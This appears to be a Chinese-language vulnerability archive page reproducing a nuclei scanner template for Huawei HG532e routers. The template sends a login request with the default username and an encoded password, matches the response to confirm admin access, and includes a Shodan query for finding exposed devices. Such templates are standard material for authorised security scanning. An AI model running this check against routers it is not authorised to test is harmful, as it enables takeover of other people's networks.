---
title: 'huawei-HG532e-default-login: Huawei HG532e Default Credential'
cve: ''
severity: 高危
type: ''
vendor: huawei
product: Huawei HG532e
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/huawei/huawei-HG532e-default-router-login.yaml
biupoc_url: https://poc.biu.life/ti/FBiV8fCkwnXcCX0bKdCFGb0MSMhL5nV71Tgcq_3qqVSAWWpCqGehDxqEKDim2KY0yxL80dCCakbJdeJTZJttcDT1A3M6zeW2MA
references:
- https://router-network.com/huawei/hg532e
- https://modemly.com/Huawei-HG532e-router-setup
- https://www.cleancss.com/router-default/Huawei/HG532e
- https://www.192-168-1-1-ip.co/router/huawei/hg532e/2186/
- https://s4e.io/tools/huawei-hg532e-default-login-scanner
- https://www.router-reset.com/info/Huawei/HG532e
- https://portforward.com/huawei/passwords/
- https://manuals.plus/huawei/huawei-default-usernames-passwords-guide
- http://sepantaisp.ir/fa/%D8%A2%D9%85%D9%88%D8%B2%D8%B4-%D8%AA%D9%86%D8%B8%DB%8C%D9%85-%DA%A9%D8%B1%D8%AF%D9%86-%D9%85%D9%88%D8%AF%D9%85-huawei-hg532e/
- https://www.hardreset.info/devices/huawei/huawei-hg532e-etisalat/faq/default-login/default-login-huawei/
---

# huawei-HG532e-default-login: Huawei HG532e Default Credential

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FBiV8fCkwnXcCX0bKdCFGb0MSMhL5nV71Tgcq_3qqVSAWWpCqGehDxqEKDim2KY0yxL80dCCakbJdeJTZJttcDT1A3M6zeW2MA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei HG532e
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huawei HG532e default admin credentials were discovered.

## PoC

```yaml
id: huawei-HG532e-default-login

info:
  name: Huawei HG532e Default Credential
  author: pussycat0x
  severity: high
  description: Huawei HG532e default admin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:h:huawei:hg532e:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.html:"HG532e"
    product: hg532e
    vendor: huawei
  tags: default-login,huawei,vuln

http:
  - raw:
      - |
        POST /index/login.cgi HTTP/1.1
        Host: {{Hostname}}
        Cookie: Language=en; FirstMenu=Admin_0; SecondMenu=Admin_0_0; ThirdMenu=Admin_0_0_0
        Content-Type: application/x-www-form-urlencoded

        Username=user&Password=MDRmODk5NmRhNzYzYjdhOTY5YjEwMjhlZTMwMDc1NjllYWYzYTYzNTQ4NmRkYWIyMTFkNTEyYzg1YjlkZjhmYg%3D%3D

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Set-Cookie: SessionID'

      - type: word
        part: body
        words:
          - "<title>replace</title>"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a10295dd66ce837510c593b314f59bfebdb5c0fab4690ceacd21151aa9ac529f02201d53ce16a326af87613e20687e23d7fdf2386b15ff736173d1631f4610753b90:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huawei-hg532e-default-login-huawei-hg532e-default-credential.yaml`](../../pocs/2025/2025_huawei-hg532e-default-login-huawei-hg532e-default-credential.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/huawei/huawei-HG532e-default-router-login.yaml
- https://router-network.com/huawei/hg532e
- https://modemly.com/Huawei-HG532e-router-setup
- https://www.cleancss.com/router-default/Huawei/HG532e
- https://www.192-168-1-1-ip.co/router/huawei/hg532e/2186/
- https://s4e.io/tools/huawei-hg532e-default-login-scanner
- https://www.router-reset.com/info/Huawei/HG532e
- https://portforward.com/huawei/passwords/
- https://manuals.plus/huawei/huawei-default-usernames-passwords-guide
- http://sepantaisp.ir/fa/%D8%A2%D9%85%D9%88%D8%B2%D8%B4-%D8%AA%D9%86%D8%B8%DB%8C%D9%85-%DA%A9%D8%B1%D8%AF%D9%86-%D9%85%D9%88%D8%AF%D9%85-huawei-hg532e/
- https://www.hardreset.info/devices/huawei/huawei-hg532e-etisalat/faq/default-login/default-login-huawei/
